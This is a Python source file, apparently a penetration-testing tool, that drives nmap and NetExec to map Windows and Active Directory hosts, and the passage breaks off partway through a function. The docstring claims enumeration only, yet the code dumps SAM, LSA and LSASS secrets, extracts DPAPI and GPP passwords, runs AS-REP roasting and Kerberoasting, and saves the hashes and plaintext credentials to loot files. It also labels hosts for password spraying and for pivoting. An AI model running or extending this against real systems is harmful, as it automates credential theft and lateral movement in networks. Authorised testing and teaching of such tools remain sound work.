#!/usr/bin/env python3
"""
nxc4 — nmap recon  →  nxc intel  →  suggested next commands

Three stages, one command:

  1. PROBE    nmap -sV (+ safe NSE) builds a real service map per host
  2. INTEL    nxc is run per discovered service, on the port it actually
              lives on, with whatever credentials you supplied
  3. NEXT     prints (and optionally scripts) the follow-up commands that
              the findings justify

Enumeration only — nxc4 never exploits.  Every suggestion is a command
you run yourself, deliberately.

Requires: nmap and nxc (NetExec) on PATH.
"""
from __future__ import annotations

import argparse
import ipaddress
import os
import re
import shlex
import shutil
import signal
import subprocess
import sys
import threading
import time
import xml.etree.ElementTree as ET
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from datetime import datetime

VERSION = "4.0"

# ─── Colors ────────────────────────────────────────────────────────────
R = G = Y = B = C = BOLD = DIM = RST = ""
_CODES = {"R":"\033[91m","G":"\033[92m","Y":"\033[93m","B":"\033[94m",
          "C":"\033[96m","BOLD":"\033[1m","DIM":"\033[2m","RST":"\033[0m"}

def colors_on(enable: bool) -> None:
    if not enable:
        return
    for k, v in _CODES.items():
        globals()[k] = v


# ─── Protocol config ───────────────────────────────────────────────────
ALL_PROTOCOLS = ["smb", "ldap", "winrm", "wmi", "rdp", "mssql",
                 "ssh", "ftp", "vnc", "nfs"]

# Canonical port per nxc protocol.  Used to decide whether --port is needed.
STD_PORT = {
    "smb": 445, "ldap": 389, "winrm": 5985, "wmi": 135, "rdp": 3389,
    "mssql": 1433, "ssh": 22, "ftp": 21, "vnc": 5900, "nfs": 2049,
}
# Protocols that accept --local-auth
LOCAL_AUTH_PROTOS = {"smb", "winrm", "wmi", "rdp", "mssql"}
# Protocols only meaningful on Windows (skip for hash/kerberos auth elsewhere)
WINDOWS_PROTOS = {"smb", "winrm", "wmi", "rdp", "mssql", "ldap"}

# nmap service name → nxc protocol
SERVICE_TO_PROTO = {
    "microsoft-ds": "smb", "netbios-ssn": "smb", "smb": "smb",
    "ldap": "ldap", "ldapssl": "ldap", "globalcatldap": "ldap",
    "wsman": "winrm", "wsmans": "winrm",
    "msrpc": "wmi",
    "ms-wbt-server": "rdp", "rdp": "rdp",
    "ms-sql-s": "mssql", "ms-sql-m": "mssql", "mssql": "mssql",
    "ssh": "ssh",
    "ftp": "ftp", "ftps": "ftp",
    "vnc": "vnc", "vnc-http": "vnc",
    "nfs": "nfs",
}
# Ports that mean WinRM even when nmap labels the service "http"
WINRM_PORTS = {5985, 5986, 47001}
# Ports that are never a browsable web app even though "http" appears
NOT_WEB_PORTS = WINRM_PORTS | {593}      # 593 = RPC-over-HTTP

NMAP_SAFE_SCRIPTS = ("smb2-security-mode,smb-security-mode,smb-os-discovery,"
                     "rdp-ntlm-info,ldap-rootdse,ftp-anon")
NMAP_TOP_PORTS = 1000
NMAP_TIMEOUT   = 3600
NXC_TIMEOUT    = 30
PROC_TIMEOUT   = 45
MAX_CIDR_HOSTS = 1024

# Non-nxc services worth calling out in stage 3
EXTRA_SERVICE_HINTS = {
    "mysql":   ("MySQL",      "mysql -h {ip} -P {port} -u root -p"),
    "postgresql": ("Postgres","psql -h {ip} -p {port} -U postgres"),
    "mongodb": ("MongoDB",    "mongosh mongodb://{ip}:{port}"),
    "redis":   ("Redis",      "redis-cli -h {ip} -p {port}"),
    "oracle":  ("Oracle",     "odat all -s {ip} -p {port}"),
    "telnet":  ("Telnet",     "telnet {ip} {port}"),
    "snmp":    ("SNMP",       "snmpwalk -v2c -c public {ip}"),
}


# ─── Data ──────────────────────────────────────────────────────────────
@dataclass(frozen=True)
class NmapPort:
    port: int
    transport: str
    service: str
    product: str = ""
    version: str = ""
    tunnel: str = ""

    @property
    def banner(self) -> str:
        return " ".join(x for x in (self.product, self.version) if x)


@dataclass
class HostProbe:
    ip: str
    ports: list[NmapPort] = field(default_factory=list)
    hostscripts: dict[str, str] = field(default_factory=dict)
    portscripts: dict[int, dict[str, str]] = field(default_factory=dict)
    os_guess: str = ""

    # ── derived facts ──
    @property
    def is_dc(self) -> bool:
        return self.has(88) and self.has(389)

    def has(self, port: int) -> bool:
        return any(p.port == port for p in self.ports)

    def script(self, name: str) -> str:
        """Script output from either hostscript or any port."""
        if name in self.hostscripts:
            return self.hostscripts[name]
        for scripts in self.portscripts.values():
            if name in scripts:
                return scripts[name]
        return ""

    @property
    def signing_required(self) -> bool | None:
        """True/False/None.  nmap wording:
             'enabled and required'     → True
             'enabled but not required' → False  (relay candidate)
             'disabled'                 → False
        """
        txt = (self.script("smb2-security-mode")
               or self.script("smb-security-mode")).lower()
        if not txt:
            return None
        if "not required" in txt or "disabled" in txt:
            return False
        if "required" in txt:
            return True
        return None

    def web_ports(self) -> list[tuple[int, str]]:
        """[(port, scheme)] for genuinely browsable HTTP services."""
        out = []
        for p in self.ports:
            if p.port in NOT_WEB_PORTS:
                continue
            svc = p.service.lower()
            if "http" in svc or svc in ("https-alt", "http-alt", "http-proxy"):
                secure = ("https" in svc or p.tunnel == "ssl"
                          or p.port in (443, 8443))
                out.append((p.port, "https" if secure else "http"))
        return out

    def plan(self, selected: list[str]) -> tuple[list[str], dict[str, int]]:
        """→ (protocols to scan, {proto: port}).

        Picks the STANDARD port when it is open, and only falls back to a
        non-standard one when the standard port is closed.  (The naive
        'first match wins' rule sends SMB to 139 and breaks it.)
        """
        found: dict[str, list[int]] = {}
        for p in self.ports:
            if p.transport != "tcp":
                continue
            svc = p.service.lower()
            proto = SERVICE_TO_PROTO.get(svc)
            if proto is None and p.port in WINRM_PORTS:
                proto = "winrm"
            if proto is None:
                for cand, std in STD_PORT.items():
                    if std == p.port:
                        proto = cand
                        break
            if proto is None or proto not in selected:
                continue
            found.setdefault(proto, []).append(p.port)

        protos, ports = [], {}
        for proto, plist in found.items():
            std = STD_PORT[proto]
            ports[proto] = std if std in plist else sorted(plist)[0]
            protos.append(proto)
        protos.sort(key=lambda x: ALL_PROTOCOLS.index(x))
        return protos, ports


@dataclass
class Hit:
    protocol: str
    user: str
    secret: str
    domain: str = ""
    is_admin: bool = False
    is_guest: bool = False
    local_auth: bool = False
    raw: str = ""


@dataclass
class HostResult:
    ip: str
    probe: HostProbe | None = None
    hostname: str = ""
    domain: str = ""
    is_dc: bool = False
    protocols: list[str] = field(default_factory=list)
    ports_used: dict[str, int] = field(default_factory=dict)
    lines: list[tuple[str, int, str, str]] = field(default_factory=list)  # proto,port,marker,msg
    info_lines: list[tuple[str, str]] = field(default_factory=list)
    hits: list[Hit] = field(default_factory=list)
    anon_smb: bool = False
    shares: list[str] = field(default_factory=list)
    loot: dict[str, list[str]] = field(default_factory=dict)  # hashes/asrep/kerb/creds/...
    findings: list[tuple[str, str]] = field(default_factory=list)  # (label, clean text)
    modules_ran: list[str] = field(default_factory=list)
    error: str = ""


# ─── nxc output parsing ────────────────────────────────────────────────
_MARKER = re.compile(r"\[([-+*!])\]")
_ANSI   = re.compile(r"\033\[[0-9;]*m")

def parse_nxc_line(line: str) -> tuple[str, str]:
    line = _ANSI.sub("", line).strip()
    m = _MARKER.search(line)
    if not m:
        return "", ""
    return f"[{m.group(1)}]", line[m.end():].strip()

def parse_hit(msg: str) -> tuple[str, str, str, bool, bool]:
    """'DOMAIN\\user:secret (Pwn3d!)' → (domain, user, secret, admin, guest)"""
    admin = "Pwn3d!" in msg or "(admin)" in msg.lower()
    body = msg.split("(")[0].strip()
    domain = user = secret = ""
    if "\\" in body:
        domain, body = body.split("\\", 1)
    if ":" in body:
        user, secret = body.split(":", 1)
    else:
        user = body
    guest = user.lower() in ("guest", "") and not admin
    return domain.strip(), user.strip(), secret.strip(), admin, guest

def grab(pattern: str, text: str) -> str:
    m = re.search(pattern, text, re.I)
    return m.group(1).strip() if m else ""

_IP_RE = re.compile(r"\b(\d{1,3}(?:\.\d{1,3}){3})\b")
def extract_ip(text: str) -> str:
    m = _IP_RE.search(text)
    return m.group(1) if m else ""


# ─── Stage 1: nmap ─────────────────────────────────────────────────────
def build_nmap_cmd(targets: list[str], xml_path: str, *, full: bool,
                   scripts: bool, raw: str | None, extra_timing: str) -> list[str]:
    cmd = ["nmap", "--open", "-sV", "-oX", xml_path]
    if raw:
        cmd[1:1] = shlex.split(raw)
    else:
        cmd += ["-p-"] if full else ["--top-ports", str(NMAP_TOP_PORTS)]
        cmd += [extra_timing]
        if scripts:
            cmd += ["--script", NMAP_SAFE_SCRIPTS]
    return cmd + list(targets)


def parse_nmap_xml(path: str) -> dict[str, HostProbe]:
    probes: dict[str, HostProbe] = {}
    try:
        root = ET.parse(path).getroot()
    except (OSError, ET.ParseError) as exc:
        print(f"{Y}[!] could not parse nmap XML: {exc}{RST}", file=sys.stderr)
        return probes

    for host in root.findall("host"):
        st = host.find("status")
        if st is not None and st.get("state") == "down":
            continue
        ip = ""
        for a in host.findall("address"):
            if a.get("addrtype") in ("ipv4", "ipv6"):
                ip = a.get("addr", "")
                break
        if not ip:
            continue
        hp = HostProbe(ip=ip)

        for port in host.findall("./ports/port"):
            state = port.find("state")
            if state is None or state.get("state") != "open":
                continue
            svc = port.find("service")
            pnum = int(port.get("portid", "0") or 0)
            hp.ports.append(NmapPort(
                port=pnum,
                transport=port.get("protocol", "tcp"),
                service=(svc.get("name", "") if svc is not None else ""),
                product=(svc.get("product", "") if svc is not None else ""),
                version=(svc.get("version", "") if svc is not None else ""),
                tunnel=(svc.get("tunnel", "") if svc is not None else ""),
            ))
            ps = {s.get("id", ""): (s.get("output", "") or "")
                  for s in port.findall("script")}
            if ps:
                hp.portscripts[pnum] = ps

        # host-level scripts (smb2-security-mode and smb-os-discovery live HERE)
        for s in host.findall("./hostscript/script"):
            hp.hostscripts[s.get("id", "")] = s.get("output", "") or ""

        os_el = host.find("./os/osmatch")
        if os_el is not None:
            hp.os_guess = os_el.get("name", "")
        if not hp.os_guess:
            disc = hp.script("smb-os-discovery")
            hp.os_guess = grab(r"OS:\s*([^\n]+)", disc)

        probes[ip] = hp
    return probes


# ─── Engine ────────────────────────────────────────────────────────────
class Nxc4:
    def __init__(self, args: argparse.Namespace, targets: list[str]) -> None:
        self.a = args
        self.targets = targets
        self.probes: dict[str, HostProbe] = {}
        self.results: list[HostResult] = []
        self._stop = threading.Event()
        self._procs: set[subprocess.Popen] = set()
        self._lock = threading.Lock()
        self.log_file = args.output or (
            datetime.now().strftime("nxc4_%Y-%m-%d_%H-%M-%S") + ".log")
        self.loot_dir = args.loot_dir or os.path.join(os.getcwd(), "nxc4-loot")
        self.pivots: list = []
        self._loot_files: dict = {}

    # ── process helper ──
    def run_proc(self, cmd: list[str], timeout: float,
                 stream: bool = False) -> tuple[str, str, bool]:
        if self._stop.is_set():
            raise InterruptedError
        try:
            proc = subprocess.Popen(
                cmd, stdout=(None if stream else subprocess.PIPE),
                stderr=(None if stream else subprocess.PIPE), text=True)
        except FileNotFoundError as exc:
            return "", f"not found: {exc.filename}", False
        with self._lock:
            self._procs.add(proc)
        try:
            try:
                out, err = proc.communicate(timeout=timeout)
                return out or "", err or "", False
            except subprocess.TimeoutExpired:
                proc.kill()
                try:
                    proc.communicate(timeout=2)
                except subprocess.TimeoutExpired:
                    pass
                return "", "", True
        finally:
            with self._lock:
                self._procs.discard(proc)

    def cancel(self) -> None:
        self._stop.set()
        with self._lock:
            for p in list(self._procs):
                try:
                    p.terminate()
                except OSError:
                    pass

    # ── STAGE 1 ──
    def stage_probe(self) -> None:
        if self.a.xml:
            say("*", f"stage 1 — ingesting nmap XML: {self.a.xml}")
            self.probes = parse_nmap_xml(self.a.xml)
        else:
            xml_path = self.a.nmap_xml_out or os.path.splitext(self.log_file)[0] + ".nmap.xml"
            timing = f"-T{self.a.timing}"
            cmd = build_nmap_cmd(self.targets, xml_path, full=self.a.full,
                                 scripts=self.a.scripts,
                                 raw=self.a.nmap_args, extra_timing=timing)
            scope = ("all 65535 ports" if self.a.full
                     else f"top {NMAP_TOP_PORTS} ports")
            if self.a.nmap_args:
                scope = "custom nmap args"
            say("*", f"stage 1 — discover: nmap {scope}, -sV"
                     f"{' + NSE' if self.a.scripts else ''} "
                     f"over {len(self.targets)} target(s)")
            say(" ", f"{DIM}{' '.join(cmd)}{RST}")
            say(" ", f"{DIM}nmap output streams below — this is the slow stage{RST}\n")
            t0 = time.time()
            try:
                # stream nmap straight to the terminal so it is never silent
                self.run_proc(cmd, NMAP_TIMEOUT, stream=True)
            except InterruptedError:
                return
            say("*", f"nmap finished in {time.time()-t0:.0f}s  →  {xml_path}")
            self.probes = parse_nmap_xml(xml_path)

        n_ports = sum(len(h.ports) for h in self.probes.values())
        say("*", f"stage 1 result: {len(self.probes)} host(s), {n_ports} open port(s)")
        print()

    # ── STAGE 2 ──
    def nxc_cmd(self, proto: str, ip: str, port: int,
                user: str, secret: str, local: bool) -> list[str]:
        cmd = ["nxc", proto, ip, "-u", user]
        if self.a.kerberos and user:
            cmd.append("--use-kcache")
        elif self.a.hash:
            cmd += ["-H", secret]
        else:
            cmd += ["-p", secret]
        if local:
            cmd.append("--local-auth")
        if port != STD_PORT.get(proto):
            cmd += ["--port", str(port)]
        cmd += ["--timeout", str(NXC_TIMEOUT), "--log", self.log_file]
        return cmd

    def scan_proto(self, res: HostResult, proto: str, port: int,
                   local: bool) -> None:
        user   = self.a.user or ""
        secret = self.a.hash or self.a.password or ""
        cmd = self.nxc_cmd(proto, res.ip, port, user, secret, local)
        try:
            out, err, timed = self.run_proc(cmd, PROC_TIMEOUT)
        except InterruptedError:
            return
        if timed:
            res.info_lines.append((proto, f"{Y}timed out{RST}"))
            return
        got = False
        for raw in out.split("\n"):
            marker, msg = parse_nxc_line(raw)
            if not marker:
                continue
            got = True
            if not res.hostname:
                res.hostname = grab(r"\(name:([^)]+)\)", msg)
            # Local-auth scans report the MACHINE name as the domain, so only
            # trust domain from a domain-scope scan, and never when it just
            # echoes the hostname.
            if not local and not res.domain:
                d = grab(r"\(domain:([^)]+)\)", msg)
                if d and d.lower() != (res.hostname or "").lower():
                    res.domain = d
            if marker == "[*]" and not local:
                res.lines.append((proto, port, "*", msg))
            elif marker == "[+]":
                d, u, s, adm, gst = parse_hit(msg)
                res.hits.append(Hit(protocol=proto, user=u or user,
                                    secret=s or secret, domain=d,
                                    is_admin=adm, is_guest=gst,
                                    local_auth=local, raw=msg))
                res.lines.append((proto, port, "+", msg))
            elif marker == "[!]" or (marker == "[-]" and self.a.verbose):
                res.lines.append((proto, port, "-", msg))
        if not got and err.strip() and self.a.verbose:
            res.lines.append((proto, port, "-", err.strip().split("\n")[0]))

    def scan_anon_smb(self, res: HostResult, port: int) -> None:
        cmd = ["nxc", "smb", res.ip, "-u", "", "-p", ""]
        if port != 445:
            cmd += ["--port", str(port)]
        cmd += ["--timeout", str(NXC_TIMEOUT), "--log", self.log_file]
        try:
            out, _, timed = self.run_proc(cmd, PROC_TIMEOUT)
        except InterruptedError:
            return
        if timed:
            return
        for raw in out.split("\n"):
            marker, msg = parse_nxc_line(raw)
            if marker == "[+]":
                res.anon_smb = True
                res.lines.append(("smb", port, "+", "null/anonymous session allowed"))
            if marker == "[*]" and not res.hostname:
                res.hostname = grab(r"\(name:([^)]+)\)", msg)
                res.domain   = res.domain or grab(r"\(domain:([^)]+)\)", msg)

    def enum_shares(self, res: HostResult, port: int) -> None:
        cmd = ["nxc", "smb", res.ip, "-u", self.a.user or "",
               "-p", self.a.password or "", "--shares"]
        if port != 445:
            cmd += ["--port", str(port)]
        cmd += ["--timeout", str(NXC_TIMEOUT)]
        try:
            out, _, timed = self.run_proc(cmd, PROC_TIMEOUT)
        except InterruptedError:
            return
        if timed:
            return
        for raw in out.split("\n"):
            marker, msg = parse_nxc_line(raw)
            if marker in ("[+]", "[*]") and re.search(r"READ|WRITE", msg):
                res.shares.append(msg)

    # ── module stage: run the valuable nxc modules the access unlocks ──
    def ensure_loot(self) -> str:
        os.makedirs(self.loot_dir, exist_ok=True)
        return self.loot_dir

    def build_module_plan(self, res: HostResult) -> list[dict]:
        """Curated, exam-focused, ENUMERATION/credential-read modules only.
        Nothing here coerces, exploits, or modifies the target."""
        specs: list[dict] = []
        def S(proto, args, label, **kw):
            specs.append(dict(proto=proto, args=args, label=label, **kw))

        hits = {h.protocol: h for h in res.hits if not h.is_guest}
        smb, ldap, mssql = hits.get("smb"), hits.get("ldap"), hits.get("mssql")
        smb_admin = bool(smb and smb.is_admin)
        psmb  = res.ports_used.get("smb", 445)
        pldap = res.ports_used.get("ldap", 389)
        pmss  = res.ports_used.get("mssql", 1433)
        ld    = self.ensure_loot() if (ldap and res.is_dc) else self.loot_dir
        asrep = os.path.join(ld, f"{res.ip}.asrep")
        kerb  = os.path.join(ld, f"{res.ip}.kerb")

        # SMB with any valid account
        if smb:
            S("smb", ["--shares"], "shares", port=psmb, save=True)
            S("smb", ["--pass-pol"], "pass-pol", port=psmb, save=True)
            S("smb", ["--users"], "local-users", port=psmb, save=True, cap=30)
            S("smb", ["--loggedon-users"], "loggedon", port=psmb, save=True, cap=15)
            S("smb", ["-M", "gpp_password"], "gpp_password", port=psmb, loot="creds")
            S("smb", ["-M", "gpp_autologin"], "gpp_autologin", port=psmb, loot="creds")
            S("smb", ["-M", "enum_av"], "enum_av", port=psmb, cap=4)
        elif res.anon_smb:
            S("smb", ["--shares"], "shares", port=psmb, save=True)
            S("smb", ["--rid-brute", "4000"], "rid-brute", port=psmb, save=True, cap=30)
            S("smb", ["--pass-pol"], "pass-pol", port=psmb, save=True)

        # Local-admin on the box → read local secrets + find pivot paths
        if smb_admin:
            S("smb", ["--sam"], "sam", port=psmb, loot="hashes")
            S("smb", ["--lsa"], "lsa", port=psmb, loot="hashes")
            S("smb", ["-M", "lsassy"], "lsassy", port=psmb, loot="creds")
            S("smb", ["-M", "enum_interfaces"], "enum_interfaces", port=psmb)
            S("smb", ["--dpapi"], "dpapi", port=psmb, loot="creds", cap=20)

        # DC via LDAP → the AD gold
        if ldap and res.is_dc:
            S("ldap", ["--users"], "users", port=pldap, save=True, cap=40)
            S("ldap", ["--groups"], "groups", port=pldap, save=True, cap=40)
            S("ldap", ["-M", "get-desc-users"], "get-desc-users", port=pldap,
              loot="creds", save=True, cap=30)
            S("ldap", ["--asreproast", asrep], "asreproast", port=pldap,
              loot="asrep", outfile=asrep, mode=18200)
            S("ldap", ["--kerberoasting", kerb], "kerberoasting", port=pldap,
              loot="kerb", outfile=kerb, mode=13100)
            S("ldap", ["--trusted-for-delegation"], "unconstrained-deleg", port=pldap, save=True)
            S("ldap", ["--password-not-required"], "passwd-not-req", port=pldap, save=True)
            S("ldap", ["-M", "maq"], "maq", port=pldap, cap=3)
            S("ldap", ["-M", "adcs"], "adcs", port=pldap, save=True, cap=20)
            S("ldap", ["-M", "laps"], "laps", port=pldap, loot="creds", save=True)

        if mssql:
            S("mssql", ["-M", "mssql_priv"], "mssql_priv", port=pmss)

        if self.a.deep and smb:
            S("smb", ["-M", "spider_plus"], "spider_plus", port=psmb, cap=20)
        return specs

    _NTLM_RE = re.compile(r"[A-Za-z0-9._$\\-]+:\d+:[a-f0-9]{32}:[a-f0-9]{32}:::")   # SAM: user:rid:lm:nt:::
    _LSA_NTLM = re.compile(r"^([^\s:]+):([a-f0-9]{32}):([a-f0-9]{32}):::")           # LSA: name:lm:nt:::
    _DCC2_RE = re.compile(r"\$DCC2\$\S+")
    _KRB_RE  = re.compile(r"\$krb5(?:asrep|tgs)\$")
    _KEY_MARKERS = ("aes256-cts", "aes128-cts", "des-cbc", "plain_password_hex",
                    "dpapi_machinekey", "dpapi_userkey", "NL$KM")
    # the login-confirmation line nxc echoes on every call — pure noise in modules
    _AUTH_ECHO = re.compile(r"^[^\\]+\\[^:\s]+:[^\s:]+(?:\s+\(Pwn3d!\))?$")

    def parse_secret_files(self, res: HostResult, paths: list[str]) -> None:
        """Read nxc's --lsa .secrets/.cached files and pull EVERYTHING usable:
        NTLM hashes, machine-account hash, DCC2 cached creds, and — the one that
        matters most — plaintext service/autologon passwords."""
        for path in paths:
            if not path or not os.path.exists(path):
                continue
            try:
                lines = open(path, encoding="utf-8", errors="replace").read().splitlines()
            except OSError:
                continue
            for ln in lines:
                ln = _ANSI.sub("", ln).strip()
                if not ln:
                    continue
                if self._NTLM_RE.search(ln):
                    res.loot.setdefault("hashes", []).append(self._NTLM_RE.search(ln).group(0))
                    continue
                dm = self._DCC2_RE.search(ln)
                if dm:
                    res.loot.setdefault("dcc2", []).append(dm.group(0)); continue
                lm = self._LSA_NTLM.match(ln)
                if lm:
                    res.loot.setdefault("hashes", []).append(lm.group(0))
                    res.loot.setdefault("machine", []).append((lm.group(1), lm.group(3)))
                    continue
                if any(k in ln for k in self._KEY_MARKERS):
                    continue   # kerberos keys / dpapi / hex blob — not a usable login
                # what's left in name:value form is a PLAINTEXT credential
                if ":" in ln:
                    name, _, val = ln.partition(":")
                    name, val = name.strip(), val.strip()
                    if (name and val and " " not in name
                            and not re.fullmatch(r"[0-9a-fA-F]{32,}", val)):
                        res.loot.setdefault("plaintext", []).append((name, val))

    def run_module(self, res: HostResult, spec: dict) -> None:
        if self._stop.is_set():
            return
        proto, port, label = spec["proto"], spec["port"], spec["label"]
        user   = self.a.user or ""
        secret = self.a.hash or self.a.password or ""
        if "outfile" in spec:
            self.ensure_loot()
        if label == "shares" and not self.a.user:   # anon shares
            cmd = ["nxc", proto, res.ip, "-u", "", "-p", ""]
        else:
            cmd = ["nxc", proto, res.ip, "-u", user]
            if self.a.kerberos and user:
                cmd.append("--use-kcache")
            elif self.a.hash:
                cmd += ["-H", secret]
            else:
                cmd += ["-p", secret]
        if port != STD_PORT.get(proto):
            cmd += ["--port", str(port)]
        cmd += spec["args"] + ["--timeout", str(NXC_TIMEOUT)]
        try:
            out, err, timed = self.run_proc(cmd, PROC_TIMEOUT + 15)
        except InterruptedError:
            return
        res.modules_ran.append(label)
        if timed:
            res.findings.append((label, f"{Y}timed out{RST}"))
            return

        # ── harvest loot from the raw output (no raw files kept) ──
        for raw in out.split("\n"):
            clean = _ANSI.sub("", raw).rstrip()
            if not clean:
                continue
            hm = self._NTLM_RE.search(clean)
            if hm:
                res.loot.setdefault("hashes", []).append(hm.group(0))
            if "LSA secret" in clean or ".secrets" in clean or ".cached" in clean:
                paths = re.findall(r"(/\S+\.(?:secrets|cached))", clean)
                if paths:
                    self.parse_secret_files(res, paths)
            _, msg = parse_nxc_line(clean)
            if (msg and re.search(r"cpassword|Password\s*[:=]\s*\S|Found credential", msg)
                    and not re.search(r"password (info|policy)", msg, re.I)):
                res.loot.setdefault("creds", []).append(msg)
        if "outfile" in spec and os.path.exists(spec["outfile"]):
            try:
                roast = [l.strip() for l in open(spec["outfile"])
                         if self._KRB_RE.search(l)]
            except OSError:
                roast = []
            if roast:
                res.loot[spec["loot"]] = roast

        # ── turn the raw output into ONE clean finding line ──
        finding = self.summarize(label, out, res, spec)
        if finding:
            res.findings.append((label, finding))

    # ── parse nxc output into clean, human findings ──
    def _rows(self, out: str) -> list[list[str]]:
        """Strip nxc's 'PROTO IP PORT HOST' prefix, return payload fields per row."""
        rows = []
        for raw in out.split("\n"):
            clean = _ANSI.sub("", raw).rstrip()
            if not clean:
                continue
            parts = re.split(r"\s{2,}", clean)
            if len(parts) >= 5 and _IP_RE.fullmatch(parts[1] or ""):
                rows.append(parts[4:])
        return rows

    def _usernames(self, out: str) -> list[str]:
        names = []
        for r in self._rows(out):
            tok = r[0]
            if (re.fullmatch(r"[A-Za-z0-9._-]{1,64}\$?", tok)
                    and not tok.startswith(("-", "[", "Username"))
                    and tok not in ("Share", "Permissions", "Remark")):
                names.append(tok)
        return names

    def summarize(self, label: str, out: str, res: HostResult, spec: dict) -> str:
        rows = self._rows(out)
        if label == "shares":
            read, write = [], []
            for r in rows:
                if len(r) >= 2 and not r[0].startswith(("[", "-", "Share")):
                    if "WRITE" in r[1]:   write.append(r[0])
                    elif "READ" in r[1]:  read.append(r[0])
            out_parts = []
            if write: out_parts.append(f"{R}WRITE: {', '.join(write)}{RST}")
            if read:  out_parts.append(f"readable: {', '.join(read)}")
            return "  ".join(out_parts) or "no shares readable"
        if label in ("users", "local-users", "rid-brute"):
            names = [n for n in self._usernames(out) if not n.endswith("$")]
            res.loot.setdefault("users", []).extend(names)
            uniq = sorted(set(names))
            if not uniq:
                return ""
            shown = ", ".join(uniq[:10]) + ("…" if len(uniq) > 10 else "")
            return f"{len(uniq)} users  [{shown}]"
        if label == "groups":
            names = self._usernames(out)
            return f"{len(set(names))} groups" if names else ""
        if label == "pass-pol":
            thr = grab(r"Account Lockout Threshold:\s*(\S+)", out)
            minlen = grab(r"Minimum password length:\s*(\d+)", out)
            if thr.lower() in ("none", "0", ""):
                return f"{G}no lockout{RST} — spray freely" + (f"  (min len {minlen})" if minlen else "")
            return f"{Y}lockout {thr} attempts{RST}  (min len {minlen or '?'})"
        if label in ("gpp_password", "gpp_autologin"):
            got = [c for c in res.loot.get("creds", [])]
            return f"{R}credentials found!{RST}" if got else ""
        if label in ("sam", "lsa"):
            n = len([h for h in res.loot.get("hashes", [])])
            extra = ""
            if res.loot.get("plaintext"):
                extra = f"  {R}+{len(res.loot['plaintext'])} plaintext{RST}"
            return f"{n} hash(es) harvested{extra}" if label == "sam" else (
                f"LSA secrets dumped{extra}" if extra else "LSA secrets dumped")
        if label in ("asreproast", "kerberoasting"):
            n = len(res.loot.get(spec.get("loot", ""), []))
            if n:
                return f"{R}{n} roastable{RST} → crack: hashcat -m {spec['mode']}"
            return "none roastable"
        if label == "get-desc-users":
            hits = []
            for raw in out.split("\n"):
                m = re.search(r"User:\s*(\S+)\s+description:\s*(.+)", raw)
                if m:
                    name, desc = m.group(1), m.group(2).strip()
                    if (re.search(r"pass|pwd|cred", desc, re.I)
                            and "Built-in" not in desc and "managed by the system" not in desc):
                        hits.append(f"{name}: {desc}")
            if hits:
                res.loot.setdefault("creds", []).extend(hits)
                return f"{R}" + " | ".join(hits[:3]) + RST
            return ""
        if label in ("unconstrained-deleg", "passwd-not-req"):
            names = self._usernames(out)
            tag = "unconstrained delegation" if "deleg" in label else "password not required"
            return f"{Y}{tag}: {', '.join(sorted(set(names))[:8])}{RST}" if names else ""
        if label == "adcs":
            return (f"{R}vulnerable ADCS template(s) — check ESC{RST}"
                    if re.search(r"ESC\d|vulnerable", out, re.I) else "")
        if label == "laps":
            for raw in out.split("\n"):
                c = _ANSI.sub("", raw)
                if "No result" in c or "Getting LAPS" in c:
                    continue
                m = re.search(r"Password:?\s*(\S+)", c)
                if m:
                    comp = grab(r"Computer:?\s*(\S+)", c) or "?"
                    res.loot.setdefault("creds", []).append(f"LAPS {comp}: {m.group(1)}")
                    return f"{R}LAPS password: {comp} = {m.group(1)}{RST}"
            return ""   # "No result found" → not readable, no false flag
        if label == "enum_interfaces":
            pivots = set()
            for raw in out.split("\n"):
                c = _ANSI.sub("", raw)
                if "|" not in c or "-IP Address-" in c:
                    continue
                for ip in _IP_RE.findall(c):
                    if ip == res.ip or ip.startswith(("255.", "0.", "127.")):
                        continue
                    if re.sub(r"\.\d+$", "", ip) != re.sub(r"\.\d+$", "", res.ip):
                        pivots.add(ip)
            if pivots:
                subnets = sorted({re.sub(r"\.\d+$", ".0/24", ip) for ip in pivots})
                res.loot.setdefault("pivots", []).extend(subnets)
                return (f"{R}DUAL-HOMED → pivot subnet(s): {', '.join(subnets)}{RST}"
                        f"  {DIM}(via {', '.join(sorted(pivots))}){RST}")
            return "single subnet"
        if label == "enum_av":
            av = grab(r"Found\s+(\S+)", out)
            return f"AV: {av}" if av else ""
        if label == "maq":
            q = grab(r"MachineAccountQuota:\s*(\d+)", out)
            return f"MachineAccountQuota: {q}" if q else ""
        return ""

    def stage_modules(self) -> None:
        targets = [r for r in self.results
                   if (r.hits and any(not h.is_guest for h in r.hits)) or r.anon_smb]
        if self.a.quick or not targets:
            return
        say("*", f"stage 3 — enumeration modules on {len(targets)} host(s) "
                 f"with access")
        for res in targets:
            if self._stop.is_set():
                break
            plan = self.build_module_plan(res)
            if not plan:
                continue
            # Sequential on purpose: --sam / --lsa / lsassy each dump LSASS or
            # the registry remotely and COLLIDE if run at once — parallel here
            # silently loses hashes.  One at a time is slower but reliable.
            for s in plan:
                if self._stop.is_set():
                    break
                try:
                    self.run_module(res, s)
                except Exception as exc:
                    if self.a.debug:
                        import traceback; traceback.print_exc()
            if res.findings:
                host = res.hostname or res.ip
                dc = f" {C}[DC]{RST}" if res.is_dc else ""
                print(f"\n  {BOLD}{res.ip}  {host}{RST}{dc}  "
                      f"{DIM}({len(res.modules_ran)} modules){RST}")
                for label, text in res.findings:
                    print(f"    {C}{label:<16}{RST} {text}")
        self.write_loot()
        print()

    def _dump(self, name: str, data: list[str]) -> str:
        """Write one loot file, return its path (or '')."""
        if not data:
            return ""
        self.ensure_loot()
        path = os.path.join(self.loot_dir, name)
        try:
            with open(path, "w") as f:
                f.write("\n".join(data) + "\n")
            return path
        except OSError:
            return ""

    def write_loot(self) -> None:
        """Only write files you actually need on disk: crackable hashes and
        reusable creds.  No raw dumps, no users.txt."""
        ntlm = sorted({h for r in self.results for h in r.loot.get("hashes", [])})
        dcc2 = sorted({d for r in self.results for d in r.loot.get("dcc2", [])})
        plain = sorted({f"{u}:{p}" for r in self.results
                        for u, p in r.loot.get("plaintext", [])})
        self._loot_files = {}
        if ntlm:
            p = self._dump("ntlm_hashes.txt", ntlm)
            if p: self._loot_files["ntlm"] = (p, len(ntlm))
        if dcc2:
            p = self._dump("dcc2.hash", dcc2)
            if p: self._loot_files["dcc2"] = (p, len(dcc2))
        if plain:
            p = self._dump("plaintext_creds.txt", plain)
            if p: self._loot_files["plaintext"] = (p, len(plain))
        for r in self.results:
            for k in ("asrep", "kerb"):
                if r.loot.get(k):
